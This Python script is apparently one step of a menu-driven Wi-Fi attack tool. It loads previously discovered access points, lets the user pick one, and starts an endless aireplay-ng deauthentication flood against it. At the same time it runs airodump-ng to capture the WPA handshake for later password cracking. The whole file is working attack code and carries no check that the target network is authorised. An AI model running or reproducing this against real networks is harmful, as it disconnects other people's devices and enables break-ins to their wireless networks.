#!/usr/bin/env python3
import os
import sys
import time
import subprocess
import json
from rich.console import Console
from rich.panel import Panel
from rich.prompt import IntPrompt
from utils import run, check_root, is_monitor_active, console, CAPTURE_DIR, cleanup_processes

def get_monitor_interface():
    retcode, out, _ = run(["iw", "dev"], suppress_errors=True)
    if retcode == 0:
        for line in out.splitlines():
            if "Interface" in line:
                iface = line.split()[1]
                if iface.endswith('mon') or is_monitor_active(iface):
                    return iface
    return None

def main():
    check_root()
    mon = get_monitor_interface()
    if not mon:
        console.print("[red]No monitor interface active. Use Option 1.[/red]")
        sys.exit(1)
    
    # Check discovery data from Step 2
    targets_file = "/tmp/firefly_last_targets.json"
    if not os.path.exists(targets_file):
        console.print("[red]No discovery data found. Run Option 2: Discovery first.[/red]")
        sys.exit(1)
    
    with open(targets_file, 'r') as jf:
        targets = json.load(jf)
    
    if not targets:
        console.print("[red]No targets found.[/red]")
        sys.exit(1)

    console.print("\n[bold]Select Target for Attack:[/bold]")
    for i, ap in enumerate(targets):
        console.print(f"{i+1}. {ap['essid']} ({ap['bssid']}) - Ch {ap['channel']}")
    
    choice = IntPrompt.ask("Choice", choices=[str(i+1) for i in range(len(targets))])
    selected = targets[int(choice)-1]
    
    bssid = selected['bssid']
    ch = selected['channel']
    essid = selected['essid']
    prefix = os.path.join(CAPTURE_DIR, f"capture_{int(time.time())}")
    
    # Ensure any previous attack processes are cleaned up
    cleanup_processes()
    
    console.print(Panel(f"[bold green]Starting Full Attack Session[/bold green]\nESSID: {essid}\nBSSID: {bssid}\nChannel: {ch}\n\n[cyan]Capture will run in foreground. Deauth will run in background.[/cyan]\n[yellow]Press Ctrl+C when you see a 'WPA handshake' message in the top right.[/yellow]"))
    time.sleep(3)

    # Step 1: Start aireplay-ng (deauth) in the background loop
    console.print(f"[cyan]Step 1: Starting infinite deauth loop in background...[/cyan]")
    deauth_proc = subprocess.Popen([
        "aireplay-ng", "-0", "0", "-a", bssid, mon
    ], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    
    # Save session state
    attack_info = {
        "bssid": bssid,
        "essid": essid,
        "channel": ch,
        "prefix": prefix,
        "cap_file": f"{prefix}-01.cap",
        "monitor": mon,
        "deauth_pid": deauth_proc.pid
    }
    with open("/tmp/firefly_current_attack.json", "w") as af:
        json.dump(attack_info, af)

    # Step 2: Start airodump-ng (capture) in the foreground
    console.print(f"[cyan]Step 2: Starting live capture in foreground...[/cyan]")
    try:
        # Run airodump-ng directly so user sees the progress
        subprocess.run([
            "airodump-ng", "-c", str(ch), "--bssid", bssid, 
            "--write", prefix, mon
        ])
    except KeyboardInterrupt:
        console.print("\n[yellow]Capture stopped by user.[/yellow]")
    finally:
        # Step 3: Cleanup
        deauth_proc.terminate()
        deauth_proc.wait()
        console.print(f"[green]Full Attack session ended.[/green]")
        if os.path.exists(f"{prefix}-01.cap"):
            console.print(f"[bold cyan]Now move to Option 4 (Verify Handshake).[/bold cyan]")

if __name__ == "__main__":
    main()
